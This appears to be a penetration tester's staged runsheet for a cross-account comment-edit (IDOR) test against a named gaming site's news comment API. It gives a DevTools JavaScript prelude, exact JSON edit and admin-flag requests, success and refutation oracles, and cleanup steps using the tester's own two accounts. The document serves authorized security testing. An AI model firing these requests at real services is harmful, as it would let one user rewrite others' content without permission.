# news-comments-01: cross-account comment EDIT through the news JSON controller (plus an own-object admin-flag probe)

Status: **STAGED, nothing fired.** The operator fires every rung from the named account's browser.
Card: BOLA/IDOR (vuln-classes section 1). Arsenal: M-0002 (a sibling view is outside the object scoping). The "different backend view" variant applies here.
No severity is set here. Ceiling *if true* (hypothesis only): any logged-in user can rewrite any other user's comment on any news article, which is cross-user integrity on public UGC.

## Why this is not dead ground (new variable)
- The www twin `POST /en/blog/{id}/comments/` (form-encoded, `type=save-comment`) was fired on 2026-12-15 and fully refuted: cross-edit, cross-remove, the admin flag and the reply target (journal #67/#68/#75, `execution/runsheet-blog-comments-xacct-2026-12-15.md`).
- **Not yet tested: the news controller.** It is `news.instant-gaming.com/en/api/articles/{aid}/comments`. It takes a JSON body, its CSRF field is `usid`, and that field carries the news **ssid** from `/en/api/init`. It is a separate Nuxt API host/route on a separate session (the news session is minted by SSO consume). It acts on the **same comment rows** (shared id space: www blog 23568 = news article 23568, and the www JSON shape is identical: `is_moderator_removed`, `has_guidelines_link`, `replied_user_nickname`).
- Prior: **LOW.** The row model is shared, so the ownership check probably sits in a shared service. This lane spends about 3 requests to close the "different controller" variable for good.

## Request shapes (from code)
Source chunk: `recon/deep-recon-2026-12-12/live/news/_nuxt/DeRZWLsq.js` (62128 B; also captured 2026-12-15 as `recon/authed-crawl-2026-12-15/out-20261215T121827Z/bodies/js/news.instant-gaming.com__nuxt_DeRZWLsq.e55e620935b1.js`). Beautified: `recon/deep-recon-2026-12-12/analysis/other/beautified/news_DeRZWLsq.js`.
- `send()` wrapper (raw off ~802 / beaut L78-117): `W.raw(getAPIUrl(path), {...opts, body:{...opts.body, usid: getSsid()}, ignoreResponseError:true})`. It uses ofetch, so an object body is sent as **JSON** (`content-type: application/json`). On a 401 it re-calls `GET init`, takes the new `ssid` and retries once.
- `getAPIUrl(p)` = `${origin}/${lang}/${apiBase}/${p}` with `apiBase:"api"` (news HTML runtimeConfig) → `https://news.instant-gaming.com/en/api/<p>`.
- ssid source: `GET /en/api/init` → `content.ssid` (and `content.user.user_id` when logged in). See the live body `evidence/gap-batch1-2026-12-15/20261215T175800Z-N0.body`.
- create/edit (raw off ~56796 / beaut L2311-2319 + emit L1560-1569, raw off ~42108): `POST articles/{aid}/comments` body `{content, current_comment_id, parent_comment_id, replied_comment_id, replied_user_id, usid}`. **An edit is a POST with `current_comment_id` set.** The response is `{content:{comment, isNew}}`.
- remove (beaut L1964-1969): `DELETE articles/{aid}/comments/{cid}` body `{isAdminDisable: <bool: hasPermission(news_disable_comments)>, addGuidelinesLink: <bool>, usid}`. The client sends the admin flag itself as a JSON **boolean** (www sent the *string* "false"/"1").
- read (beaut L2296-2309): `GET articles/{aid}/comments[?from=<lastId>]` (no usid).
- Rate limit (www twin): `425 "Comments rate limit reached, try in 5 minutes"`. Wait ≥5 min between save-comment calls from one account.

## Identities
- **D** `gamer-26e8c53` uid 33301295 (profile `-c`) = comment owner (victim role).
- **A** `gamer-e92adsdef4` uid 33296479 (profile `.crawl-chrome-profile`) = attacker role.
- B is not used.

## Setup
1. Pick the article: `{{AID}}` = **23568** (already used by the www lead; the old test comments there are all `[deleted]`). Open `https://news.instant-gaming.com/en/articles/23568-…` in each window. Any news page is fine; the fetches are same-origin.
2. In each window, log into news with the header Login button. It runs the SSO consume via auth.instant-gaming.com. Do not paste tokens.
3. Paste the prelude `P` into DevTools in each window. Run `await P0()` and **STOP unless** `who` matches the window: D → 33301295, A → 33296479.
```js
const API='/en/api/'; let SSID=null;
const P0=async()=>{const j=await (await fetch(API+'init',{credentials:'include',headers:{Accept:'application/json'}})).json(); SSID=j.content.ssid; return {who:j.content.user?.user_id, ssidLen:(SSID||'').length};};
const go=async(m,p,body)=>{const f=()=>fetch(API+p,{method:m,credentials:'include',headers:{'Content-Type':'application/json',Accept:'application/json'},body:JSON.stringify({...(body||{}),usid:SSID})});let r=await f(); if(r.status===401){await P0(); r=await f();} return {status:r.status, body:(await r.text()).slice(0,900)};};
const RB=async(aid)=>{const j=await (await fetch(API+`articles/${aid}/comments`,{credentials:'include',headers:{Accept:'application/json'}})).json(); return j.content.comments.slice(0,5).map(c=>({id:c.id,uid:c.user?.user_id,content:c.content,rm:c.is_removed,mod:c.is_moderator_removed,gl:c.has_guidelines_link,upd:c.updated_at,kids:(c.children||[]).map(k=>({id:k.id,uid:k.user?.user_id,content:k.content,rm:k.is_removed,mod:k.is_moderator_removed}))}));};
```
4. **S1 (D) creates the target:** `await go('POST','articles/23568/comments',{content:'igqa-news-D-target',current_comment_id:null,parent_comment_id:null,replied_comment_id:null,replied_user_id:null})`
   → expect 201 `isNew:true`. Record `comment.id` as **{{CID_D}}**. Save the request and response under `evidence/news-comments-2026-12-17/`.

## Ladder (one changed variable per request; the oracle is written before the fire)
| Rung | Side | Request (after `P`) | CONFIRM oracle | REFUTE / stop_if |
|---|---|---|---|---|
| **B0 baseline** (legit owner) | D | Wait ≥5 min after S1. `go('POST','articles/23568/comments',{content:'igqa-news-D-own-edit',current_comment_id:{{CID_D}},parent_comment_id:null,replied_comment_id:null,replied_user_id:null})` | 2xx `isNew:false`, `comment.id=={{CID_D}}`, content == marker → the edit shape works on news | 4xx → the edit shape differs on news. STOP and re-derive from the chunk before R1 |
| **R1 ⭐ cross-EDIT** | A | **Identical to B0. Only the session changes (D → A)** and the marker: `content:'igqa-news-A-xedit'` | 2xx `isNew:false` **and** D's `await RB(23568)` shows `{{CID_D}}.uid==33301295 && content=='igqa-news-A-xedit'` → **A rewrote D's comment via the news controller** | 400/403 "can't perform action on another user's comment" → **REFUTED** (the shared service enforces ownership). `isNew:true` → the server ignored the id and created a NEW A comment: note it, A removes it in cleanup, REFUTED. 425 → rate limit, not a result; wait 5 min and re-fire once |
| **R2 admin-flag type probe (OWN object only)** | D | `go('DELETE','articles/23568/comments/{{CID_D}}',{isAdminDisable:true,addGuidelinesLink:true})` | 2xx **and** `RB` shows `{{CID_D}}.mod==true` (`is_moderator_removed`) and/or `gl==true` → a non-staff session reached the moderator-disable branch with a JSON boolean (role check missing on the news route) | 401 "You are not authorized to disable a comment" → REFUTED (the same staff gate as the www R3). Go to cleanup |

Stop: the run ends when R1's oracle fires (one object proves the pattern; never edit a second comment) or when R1 refutes. R2 only reuses D's own object, which is being removed anyway. It is the cheapest proof of the moderator-branch gate and does **not** touch another user's object.

## Unfired precondition (floor: no DELETE / delete-like on another account's object)
- **Cross-REMOVE** `DELETE articles/23568/comments/{{CID_D}}` from **A** with `{isAdminDisable:false,addGuidelinesLink:false}` is reachable but **not staged**. The www twin was refuted (journal #68: 400 own-check 403). If R1 confirms, the edit already proves the missing ownership check. The operator decides separately whether a remove proof is wanted.
- **Cross admin-disable** (A, `isAdminDisable:true`, on D's comment) is not staged for the same reason. If R2 confirms on the own object, it already proves the role gate is absent.

## Cleanup (last action, always)
1. If R2 did not already remove it: D `go('DELETE','articles/23568/comments/{{CID_D}}',{isAdminDisable:false,addGuidelinesLink:false})` → 204. `RB` shows `rm:true` / `[deleted]`. (The JSON boolean `false` should hit the user path. If it 401s like the www string "false", retry once with `isAdminDisable:0`, the www-proven shape.)
2. If R1 produced a stray A comment (`isNew:true`): A deletes its own id the same way.
3. Final `RB(23568)`: no live `igqa-news-*` content remains.

## Blocked-response plan
- Likely control: a shared comment-service ownership check (`comment.user_id === session.user_id`), the same as www.
- Next single-variable experiment: the **action subpath** (news-comments-02, report + admin flag, M-0002). It is a different handler whose www client already ships `isAdminDisable`. After that, a type-juggled id on R1: `current_comment_id:"{{CID_D}}"` (string) vs the int. Fire only if R1's error is a *type/validation* error rather than the ownership message.

## Preconditions before firing
- JS drift: confirm the live news article page still loads `DeRZWLsq.js` (or re-grep the new chunk for `comments/${` and `isAdminDisable`) before firing.
- Both A and D must be logged into **news** (`P0` who-check). D has `user.feedback=true` (`isUserAllowedToComment = logged && user.feedback`, BkUBPHdH.js `Il()`).
- Traffic goes through Chrome direct (Burp dropped 2026-12-15). Export the HAR to `evidence/news-comments-2026-12-17/`.
